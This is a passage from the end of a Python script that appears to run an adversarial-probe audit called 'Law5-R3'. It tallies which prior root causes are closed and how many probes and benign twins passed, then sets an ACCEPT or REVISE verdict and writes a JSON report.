        "RC-05": "CLOSED" if (all_results["L5R3-1B-02"].get("rc05_ok") and all_results["L5R3-1B-03"]["passed"]) else "OPEN",
        "RC-06": "CLOSED" if (all_results["L5R3-1C-01"]["defended"] and all_results["L5R3-1C-03"]["defended"]) else "OPEN",
        "RC-07": "CLOSED" if (r1d01["rust_acc"] == 6 and r1d01["rust_rej"] == 4) else "OPEN",
        "RC-08": "CLOSED" if (all_results["L5R3-1D-02"]["defended"] and bool(sc11["ok"])) else "OPEN",
        "RC-09": "CLOSED" if all_results["L5R3-1D-04"]["defended"] else "OPEN",
        "RC-10": "CLOSED" if all_results["L5R3-1E-04"]["passed"] else "OPEN",
        "RC-11": "CLOSED" if py_shared["rc11_ok"] else "OPEN",
        "RC-12": "CLOSED" if (all_results["L5R3-1A-01"]["defended"] and all_results["L5R3-1A-02"]["defended"] and all_results["L5R3-1A-03"]["passed"]) else "OPEN",
        "RC-13": "CLOSED" if all_results["L5R3-1B-01"]["defended"] else "OPEN",
        "RC-14": "CLOSED" if all_results["L5R3-1C-01"]["defended"] else "OPEN",
        "RC-15": "CLOSED" if (all_results["L5R3-1C-03"]["defended"] and all_results["L5R3-1C-04"]["passed"]) else "OPEN",
        "RC-16": "CLOSED" if all_results["L5R3-1D-01"]["defended"] else "OPEN",
        "RC-17": "CLOSED" if (all_results["L5R3-1D-02"]["defended"] and all_results["L5R3-1D-03"]["passed"]) else "OPEN",
        "RC-18": "CLOSED" if (all_results["L5R3-1E-01"]["defended"] and all_results["L5R3-1E-02"]["defended"]) else "OPEN",
    }

    probe_records: list[dict[str, Any]] = []
    probes_defended = 0
    probes_broken = 0
    bt_passed = 0
    bt_total = 0
    for p in probes:
        r = all_results[p["id"]]
        rec = {
            **p,
            "defended": bool(r["defended"]),
            "passed": bool(r["passed"]),
            "root_cause_id": r.get("root_cause_id"),
            "evidence": r["evidence"],
        }
        probe_records.append(rec)
        if p["probe_type"] == "benign_twin":
            bt_total += 1
            if rec["passed"]:
                bt_passed += 1
        if rec["defended"]:
            probes_defended += 1
        else:
            probes_broken += 1

    new_rcs = build_new_root_causes(all_results)
    all_18_closed = all(v == "CLOSED" for v in prior_rc_status.values())
    verdict = (
        "ACCEPT"
        if (all_18_closed and probes_broken == 0 and bt_passed == bt_total and overlap == 0 and len(new_rcs) == 0)
        else "REVISE"
    )

    report = {
        "round": "Law5-R3",
        "commit": AUDITED_COMMIT,
        "verdict": verdict,
        "prior_rc_status": prior_rc_status,
        "total_probes": len(probe_records),
        "probes_defended": probes_defended,
        "probes_broken": probes_broken,
        "benign_twins_passed": bt_passed,
        "benign_twins_total": bt_total,
        "sha256_overlap_with_prior_298": overlap,
        "probes": probe_records,
        "new_root_causes": new_rcs,
    }
    out_path = Path(args.output)
    out_path.write_text(json.dumps(report, indent=2) + "\n", encoding="utf-8")

    print(f"\n[Law5-R3] Verdict: {verdict}")
    print(f"[Law5-R3] Prior RCs CLOSED: {sum(1 for v in prior_rc_status.values() if v == 'CLOSED')}/18 (OPEN: {[k for k, v in prior_rc_status.items() if v != 'CLOSED']})")
    print(f"[Law5-R3] Probes: {probes_defended}/{len(probe_records)} defended, {probes_broken} broken | Benign Twins: {bt_passed}/{bt_total}")
    print(f"[Law5-R3] SHA-256 overlap vs prior 298: {overlap}")
    print(f"[Law5-R3] New Root Causes: {[rc['id'] for rc in new_rcs]}")
    for rec in probe_records:
        mark = "PASS" if rec["defended"] else "BROKEN"
        print(f"  [{mark}] {rec['id']} ({rec['workstream']}, {rec['probe_type']}): {rec['evidence']}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
